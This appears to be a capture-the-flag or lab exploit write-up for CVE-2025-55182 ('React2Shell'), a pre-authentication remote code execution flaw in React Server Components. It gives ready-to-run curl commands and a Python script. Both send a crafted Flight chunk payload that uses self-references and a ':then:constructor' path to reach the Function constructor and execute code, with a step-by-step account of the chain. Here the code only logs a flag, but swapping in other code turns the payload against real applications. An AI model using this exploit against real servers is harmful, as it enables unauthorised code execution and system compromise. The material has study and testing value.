# CVE-2025-55182 (React2Shell) Exploit Blueprint

**Vulnerability**: Pre-authentication Remote Code Execution in React Server Components  
**Location**: app/api/profile/route.ts:10-125 (vulnerableReviveModel function)  
**Type**: Prototype Pollution → RCE via Function Constructor Access

## Vulnerability Summary

The `vulnerableReviveModel` function processes untrusted Flight chunks and calls `value.hasOwnProperty(i)` on attacker-controlled objects. This allows:
1. Shadowing `hasOwnProperty` with malicious references
2. Using `$@` prefix to create self-reference loops exposing internal objects
3. Using `$1:then:constructor` path traversal to reach Function constructor
4. Using `$B` blob handler prefix to trigger code execution
5. Using `status: "resolved_model"` to trigger automatic chunk initialization

## Quick Commands

```bash
# Exploit payload - triggers RCE and returns flag
curl -X POST "TARGET_URL/api/profile" \
  -F 'chunks={"0":{"status":"resolved_model","reason":-1,"_response":{"_prefix":"console.log(FLAG)//","_formData":{"get":"$1:then:constructor"}},"then":"$1:then","value":"{\"then\":\"$B\"}"},"1":"\"$@0\""}'

# Alternative payload format (same exploit)
curl -X POST "TARGET_URL/api/profile" \
  -H "Content-Type: multipart/form-data" \
  --form-string 'chunks={"0":{"status":"resolved_model","reason":-1,"_response":{"_prefix":"console.log(FLAG)//","_formData":{"get":"$1:then:constructor"}},"then":"$1:then","value":"{\"then\":\"$B\"}"},"1":"\"$@0\""}'
```

## Attack Chain

1. **Self-Reference Loop**: Chunk "1" contains `"$@0"` which returns raw chunk 0 object
2. **Prototype Traversal**: `_formData.get` is set to `"$1:then:constructor"` which resolves to:
   - `$1` → chunk 1 → raw chunk 0 object (via $@0)
   - `:then` → accesses the `.then` property
   - `:constructor` → accesses Function constructor
3. **Automatic Trigger**: `status: "resolved_model"` causes automatic chunk initialization
4. **Code Execution**: `$B` blob handler calls `_formData.get(_prefix)` which becomes `Function("console.log(FLAG)//")`
5. **Flag Extraction**: The code executes, flag is logged and returned in response

## Exploit Script

```python
#!/usr/bin/env python3
import requests
import json
import sys

TARGET = "TARGET_URL"

# CVE-2025-55182 React2Shell exploit payload
payload = {
    "0": {
        "status": "resolved_model",
        "reason": -1,
        "_response": {
            "_prefix": "console.log(FLAG)//",
            "_formData": {
                "get": "$1:then:constructor"
            }
        },
        "then": "$1:then",
        "value": '{"then":"$B"}'
    },
    "1": '"$@0"'
}

print("[*] Exploiting CVE-2025-55182 (React2Shell)")
print(f"[*] Target: {TARGET}")

# Send exploit
response = requests.post(
    f"{TARGET}/api/profile",
    files={"chunks": (None, json.dumps(payload))}
)

print(f"[*] Status: {response.status_code}")

if response.status_code == 200:
    data = response.json()
    if "flag" in data:
        print(f"[+] RCE SUCCESS!")
        print(f"[+] Flag: {data['flag']}")
        print(data['flag'])
        sys.exit(0)
    else:
        print("[-] Response received but no flag found")
        print(json.dumps(data, indent=2))
else:
    print(f"[-] Exploit failed: {response.text}")

sys.exit(1)
```

## Technical Details

The vulnerability chain:
1. `vulnerableReviveModel` processes chunk "0" 
2. Iterates properties using `value.hasOwnProperty(i)`
3. Encounters `"then": "$1:then"` reference
4. Resolves `$1` which triggers processing of chunk "1"
5. Chunk "1" is `"$@0"` - returns raw chunk 0 object (self-reference)
6. Path traversal `:then` accesses the `.then` property of chunk 0
7. `_formData.get` is set to `"$1:then:constructor"` which resolves to Function constructor
8. `status: "resolved_model"` triggers automatic initialization
9. Parsed `value` contains `"then": "$B"` which triggers blob handler
10. Blob handler calls `_formData.get(_prefix)` = `Function("console.log(FLAG)//")`
11. Code executes, flag is captured and returned

The flag will be in the JSON response under the "flag" key.
